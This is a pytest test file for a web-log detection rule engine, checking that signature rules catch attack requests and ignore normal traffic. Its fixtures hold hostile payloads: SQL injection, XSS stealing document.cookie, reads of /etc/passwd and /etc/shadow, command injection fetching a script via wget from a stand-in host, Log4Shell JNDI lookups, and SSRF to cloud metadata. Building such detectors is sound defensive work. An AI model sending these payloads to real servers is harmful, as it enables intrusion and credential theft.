"""
Tests for Step 2: decoding, attack patterns, and the rule engine.

Every rule gets BOTH kinds of test:
  * attacks it must catch          (missing one = a false negative)
  * normal requests it must ignore (flagging one = a false positive)
False positives matter as much as misses: an alert system that cries wolf
gets ignored, and then real attacks get ignored too.
"""

import pytest

from app.core.detection.rules import RuleEngine, RuleResult
from app.core.detection.severity import Severity, classify_severity
from app.core.features.patterns import decode_uri
from app.core.ingestion.parsers import parse_line


def make_line(uri: str, user_agent: str = "Mozilla/5.0", referer: str = "-") -> str:
    """Build a valid nginx log line around a URI, so tests stay short."""
    return (f'203.0.113.5 - - [01/Dec/2026:10:00:00 +0000] "GET {uri} HTTP/1.1" '
            f'200 100 "{referer}" "{user_agent}"')


def rules_hit(uri: str, user_agent: str = "Mozilla/5.0", referer: str = "-") -> set[str]:
    entry = parse_line(make_line(uri, user_agent, referer))
    assert entry is not None, "test line itself failed to parse"
    return {m.rule for m in RuleEngine().score(entry).matches}


# ---- decoding ---------------------------------------------------------------

@pytest.mark.parametrize(
    "raw, decoded",
    [
        ("/a?q=%27%20OR%201=1", "/a?q=' OR 1=1"),           # single encoding
        ("/a?f=%252e%252e%252f", "/a?f=../"),               # double: %25 -> %
        ("/a?f=%25252e", "/a?f=."),                          # triple
        ("/search?q=running+shoes", "/search?q=running shoes"),  # + means space
        ("/plain/path", "/plain/path"),                      # nothing to do
    ],
)
def test_decode_uri(raw, decoded):
    assert decode_uri(raw) == decoded


# ---- each rule: attacks it must catch ---------------------------------------

@pytest.mark.parametrize(
    "rule, uri",
    [
        ("SQL_INJECTION", "/p?id=1'%20OR%201=1--"),
        ("SQL_INJECTION", "/p?user=admin'%20OR%20'a'='a"),
        ("SQL_INJECTION", "/p?id=-1%20UNION%20ALL%20SELECT%20NULL,NULL"),
        ("SQL_INJECTION", "/login?user=admin'--"),
        ("SQL_INJECTION", "/p?id=1'%20AND%20SLEEP(5)"),
        ("SQL_INJECTION", "/p?id=1;%20WAITFOR%20DELAY%20'0:0:5'"),
        ("SQL_INJECTION", "/p?id=1;%20DROP%20TABLE%20users"),
        ("XSS", "/s?q=%3Cscript%3Ealert(1)%3C/script%3E"),
        ("XSS", "/s?q=%3Cimg%20src=x%20onerror=alert(1)%3E"),
        ("XSS", "/s?q=%3Csvg/onload=alert(1)%3E"),
        ("XSS", "/r?u=javascript:alert(document.cookie)"),
        ("PATH_TRAVERSAL", "/dl?f=../../../../etc/passwd"),
        ("PATH_TRAVERSAL", "/dl?f=..%5C..%5Cwindows%5Cwin.ini"),
        ("PATH_TRAVERSAL", "/dl?f=%252e%252e%252fetc%252fshadow"),
        ("COMMAND_INJECTION", "/ping?h=127.0.0.1;cat%20/etc/passwd"),
        ("COMMAND_INJECTION", "/ping?h=127.0.0.1|id"),
        ("COMMAND_INJECTION", "/ping?h=127.0.0.1%26%26whoami"),
        ("COMMAND_INJECTION", "/ping?h=$(wget%20http://x.example/s.sh)"),
        ("LOG4SHELL", "/?x=$%7Bjndi:ldap://evil.example/a%7D"),
        ("LOG4SHELL", "/?x=$%7B$%7Blower:j%7Dndi:ldap://evil.example/a%7D"),
        ("SSRF", "/fetch?url=http://169.254.169.254/latest/meta-data/"),
        ("SSRF", "/fetch?url=http://localhost:6379/"),
        ("SSRF", "/fetch?url=http://10.0.0.12/admin"),
        ("SSRF", "/fetch?url=gopher://127.0.0.1:25/"),
        ("FILE_INCLUSION", "/index.php?page=php://filter/resource=index"),
        ("FILE_INCLUSION", "/view?doc=file:///etc/passwd"),
        ("CRLF_INJECTION", "/r?u=/home%0d%0aSet-Cookie:%20a=b"),
        ("OPEN_REDIRECT", "/login?next=//evil.example/"),
        ("OPEN_REDIRECT", "/go?redirect=https://evil.example/"),  # param NAME gives context
        ("DOUBLE_ENCODING", "/a?x=%253Cscript"),
    ],
)
def test_rule_catches_attack(rule, uri):
    assert rule in rules_hit(uri)


def test_log4shell_in_user_agent():
    assert "LOG4SHELL" in rules_hit("/", user_agent="${jndi:ldap://evil.example/a}")


def test_log4shell_in_referer():
    assert "LOG4SHELL" in rules_hit("/", referer="${jndi:rmi://evil.example/a}")


@pytest.mark.parametrize("ua", [
    "sqlmap/1.8#stable (https://sqlmap.org)",
    "Mozilla/5.00 (Nikto/2.5.0) (Evasions:None)",
    "Mozilla/5.0 (compatible; Nuclei - Open-source project)",
    "gobuster/3.6",
])
def test_scanner_user_agents(ua):
    assert "SCANNER_UA" in rules_hit("/", user_agent=ua)


# ---- normal requests no rule may flag ---------------------------------------

@pytest.mark.parametrize(
    "uri",
    [
        "/",
        "/products?category=shoes&page=2",
        "/search?q=rock+and+roll",                 # 'and' is not SQLi on its own
        "/search?q=select+a+gift",                 # 'select' is not SQLi on its own
        "/blog/o'reilly-books",                    # a quote is not SQLi on its own
        "/search?q=it's+5+o'clock",
        "/search?q=onion+rings",                   # 'on...' but not an event handler
        "/blog/javascript-tutorial",               # 'javascript' without ':'
        "/math?expr=a<b",                          # '<' that isn't an HTML tag
        "/static/app.min.js",
        "/api/items;jsessionid=ABC123",            # Java path parameter, has ';'
        "/api/items;id=5",                         # ';id' but not the id command
        "/search?q=cats+%26+dogs",                 # a single '&'
        "/price?total=${amount}",                  # template syntax, no jndi
        "/fetch?url=https://cdn.example.com/a.png",  # SSRF needs an INTERNAL host
        "/login?next=/account",                    # relative redirect is safe
        "/search?q=100%25+cotton",                 # a real percent sign
    ],
)
def test_normal_request_is_not_flagged(uri):
    assert rules_hit(uri) == set()


@pytest.mark.parametrize("ua", [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0",
    "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)",
    "curl/8.7.1",                # automation, but not an attack tool
    "python-requests/2.32.3",
])
def test_normal_user_agents_not_flagged(ua):
    assert rules_hit("/", user_agent=ua) == set()


# ---- scoring ----------------------------------------------------------------

def test_no_match_scores_zero():
    result = RuleEngine().score(parse_line(make_line("/")))
    assert result == RuleResult(score=0.0, severity=Severity.LOW, matches=())


def test_single_rule_score_is_that_rules_score():
    result = RuleEngine().score(parse_line(make_line("/login?next=//evil.example/")))
    assert result.score == pytest.approx(0.55)


def test_extra_rules_add_a_small_boost():
    # SQLi (0.85) + DOUBLE_ENCODING (0.40): max + 0.05 per extra rule
    result = RuleEngine().score(parse_line(make_line("/p?id=1%2527%20OR%201=1--")))
    assert {m.rule for m in result.matches} == {"SQL_INJECTION", "DOUBLE_ENCODING"}
    assert result.score == pytest.approx(0.90)


def test_score_is_capped_at_one():
    uri = "/?a=$%7Bjndi:x%7D&b=;cat%20/etc/passwd&c=../../x&d=%3Cscript%3E&e=%252e"
    result = RuleEngine().score(parse_line(make_line(uri)))
    assert len(result.matches) >= 5
    assert result.score == 1.0


def test_match_records_which_field_triggered():
    result = RuleEngine().score(
        parse_line(make_line("/", user_agent="${jndi:ldap://e.example/a}")))
    assert result.matches[0].field == "user_agent"


@pytest.mark.parametrize(
    "score, expected",
    [(0.0, Severity.LOW), (0.49, Severity.LOW), (0.5, Severity.MEDIUM),
     (0.69, Severity.MEDIUM), (0.7, Severity.HIGH), (1.0, Severity.HIGH)],
)
def test_severity_boundaries(score, expected):
    assert classify_severity(score) == expected


# ---- the labelled sample log from Step 0 ------------------------------------

# Which rule should fire for each attack category in labels.csv
EXPECTED_RULE = {
    "sqli": "SQL_INJECTION",
    "xss": "XSS",
    "path_traversal": "PATH_TRAVERSAL",
    "command_injection": "COMMAND_INJECTION",
    "log4shell": "LOG4SHELL",
    "ssrf": "SSRF",
    "crlf_injection": "CRLF_INJECTION",
    "open_redirect": "OPEN_REDIRECT",
    "scanner": "SCANNER_UA",
}


def test_sample_log(labelled_lines):
    engine = RuleEngine()
    for sample in labelled_lines:
        entry = parse_line(sample.text)
        if entry is None:
            continue
        hit = {m.rule for m in engine.score(entry).matches}

        if sample.label == "normal":
            assert hit == set(), f"false positive on line {sample.line_no}: {hit}"
        elif sample.category in EXPECTED_RULE:
            assert EXPECTED_RULE[sample.category] in hit, f"missed line {sample.line_no}"


def test_brute_force_is_invisible_to_per_request_rules(labelled_lines):
    # Each brute-force line on its own is a normal-looking POST /login, so
    # signature rules alone (no behaviour passed) can't see it. Behaviour
    # rules close this gap: see tests/test_behaviour.py.
    engine = RuleEngine()
    for sample in labelled_lines:
        if sample.category == "brute_force":
            assert engine.score(parse_line(sample.text)).matches == ()


# ---- oversized requests (Step 9) ---------------------------------------------

def test_truncated_request_is_flagged_as_oversized():
    # Padding a request past what a detector inspects is a known evasion:
    # the payload hides after the cut. So being cut is itself suspicious.
    from app.core.ingestion.parsers import MAX_FIELD_LENGTH

    line = ('198.51.100.7 - - [01/Dec/2026:10:00:00 +0000] '
            f'"GET /search?q={"a" * MAX_FIELD_LENGTH}%27%20OR%201=1-- HTTP/1.1" '
            '200 10 "-" "Mozilla/5.0"')
    result = RuleEngine().score(parse_line(line))
    names = [m.rule for m in result.matches]
    assert "OVERSIZED_REQUEST" in names
    assert result.severity is Severity.MEDIUM


def test_normal_request_is_not_oversized():
    line = ('198.51.100.7 - - [01/Dec/2026:10:00:00 +0000] "GET /a?q=shoes HTTP/1.1" '
            '200 10 "-" "Mozilla/5.0"')
    assert RuleEngine().score(parse_line(line)).matches == ()
